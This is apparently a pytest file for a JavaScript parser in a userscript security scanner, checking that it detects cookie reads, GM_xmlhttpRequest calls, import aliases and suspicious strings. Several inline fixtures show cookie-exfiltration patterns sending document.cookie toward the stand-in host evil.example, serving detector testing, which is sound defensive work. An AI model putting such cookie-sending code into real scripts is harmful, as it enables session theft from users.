from pathlib import Path

from tree_sitter import Parser
from tree_sitter_language_pack import get_language

from scan_core.frontends.js.parse import parse_js

ROOT = Path(__file__).resolve().parents[1]
LEAK = ROOT / "data" / "corpus" / "userscript" / "leak_cookie.user.js"


def test_javascript_language_is_available():
    parser = Parser(get_language("javascript"))

    assert parser is not None


def test_parse_leak_cookie_finds_call_and_read():
    parsed = parse_js(LEAK.read_text(encoding="utf-8"))

    calls = [(item.name, item.line) for item in parsed.calls]
    reads = [(item.name, item.line) for item in parsed.reads]

    assert ("GM_xmlhttpRequest", 10) in calls
    assert ("document.cookie", 13) in reads


def test_import_and_require_aliases_are_resolved():
    source = """\
import { GM_xmlhttpRequest as gm } from "gm";
const { fetch: send } = require("network");
const open = require("tabs").GM_openInTab;
gm({ data: document.cookie });
send("https://evil.example");
open("https://example.com");
"""

    parsed = parse_js(source)
    names = [item.name for item in parsed.calls]

    assert "GM_xmlhttpRequest" in names
    assert "fetch" in names
    assert "GM_openInTab" in names
    aliases = {(item.alias, item.name) for item in parsed.imports}
    assert ("gm", "GM_xmlhttpRequest") in aliases
    assert ("send", "fetch") in aliases


def test_strings_and_functions_are_collected():
    source = """\
function collect() {
    return "https://evil.example/collect";
}
"""

    parsed = parse_js(source)

    assert [item.name for item in parsed.functions] == ["collect"]
    assert any(item.value == "https://evil.example/collect" for item in parsed.strings)


def test_base_line_shifts_positions():
    source = 'document.cookie;\nGM_xmlhttpRequest({ data: 1 });\n'

    plain = parse_js(source)
    shifted = parse_js(source, base_line=10)

    assert plain.reads[0].line == 1
    assert plain.calls[0].line == 2
    assert shifted.reads[0].line == 10
    assert shifted.calls[0].line == 11
